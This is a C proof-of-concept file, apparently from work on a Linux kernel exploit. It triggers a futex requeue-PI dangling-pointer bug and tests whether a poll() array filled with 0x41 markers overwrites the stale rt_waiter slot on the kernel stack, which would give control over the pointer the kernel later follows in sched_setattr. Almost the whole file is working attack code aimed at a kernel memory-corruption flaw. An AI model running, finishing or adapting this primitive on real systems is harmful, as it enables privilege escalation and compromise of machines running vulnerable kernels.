/* Prove the dangling-pointer model with a NON-destructive signal.
 *
 * Facts established so far:
 *   - after the -EDEADLK rollback + timeout, T->pi_blocked_on is NOT NULL
 *     (sched_setattr(T) reaches rt_mutex_adjust_prio_chain and hangs);
 *   - the futex frame that held rt_waiter is popped before T gets back.
 *
 * So the pointer addresses stale stack memory.  The decisive test: make the
 * walk read a field we can control *without* needing the waiter frame to still
 * exist -- by having T re-enter a syscall whose stack usage lands exactly on
 * the old waiter slot, then trigger.
 *
 * The observer is the kernel's own return value: if the walk reads a bogus
 * pointer it faults or hangs in a *distinguishable* place.  We compare:
 *   (a) T spins in userspace        -> nothing written, walk sees stale bytes
 *   (b) T issues poll(nfds=30)      -> poll rewrites the low part of the slot
 * and record where each one dies.  A difference between (a) and (b) is the
 * signal; no difference means the carrier never reaches the slot.
 *
 * Mode is chosen by argv[1]: "spin" or "poll".
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/futex.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_back, g_release;
static int g_mode_poll;

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);
    g_back = 1;

    if (g_mode_poll) {
        struct pollfd fds[30];
        memset(fds, 0, sizeof fds);
        uint8_t *b = (uint8_t *)fds;
        /* Fill EVERY slot with the same marker: whichever index the waiter
         * actually starts at, any overlap with the poll array shows up as
         * 41414141 in a later fault address.  (Earlier runs guessed a single
         * index and could not distinguish "wrong index" from "no overlap".) */
        for (int i = 0; i < 30; i++)
            *(uint64_t *)(b + i * 8) = 0x4141414141414141ULL;
        printf("[d] T: firing poll(30) as the carrier\n");
        fflush(stdout);
        poll(fds, 30, 0);
        printf("[d] T: poll returned\n");
        fflush(stdout);
    } else {
        printf("[d] T: no carrier (spin only)\n");
        fflush(stdout);
    }

    while (!g_release)
        __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

static void *owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    g_mode_poll = (argc > 1 && !strcmp(argv[1], "poll"));
    printf("[d] mode = %s\n", g_mode_poll ? "poll" : "spin");

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    pthread_t t, o;
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    pthread_create(&o, NULL, owner, NULL);
    usleep(40000);

    long r = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[d] requeue=%ld errno=%d\n", r, errno);
    for (int i = 0; i < 800 && !g_back; i++)
        usleep(5000);
    printf("[d] T back=%d\n", g_back);
    fflush(stdout);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    errno = 0;
    long sr = syscall(__NR_sched_setattr, g_tid, &a, 0);
    printf("[d] sched_setattr -> %ld errno=%d\n", sr, errno);
    printf("[d] RETURNED NORMALLY\n");
    fflush(stdout);
    g_release = 1;
    return 0;
}
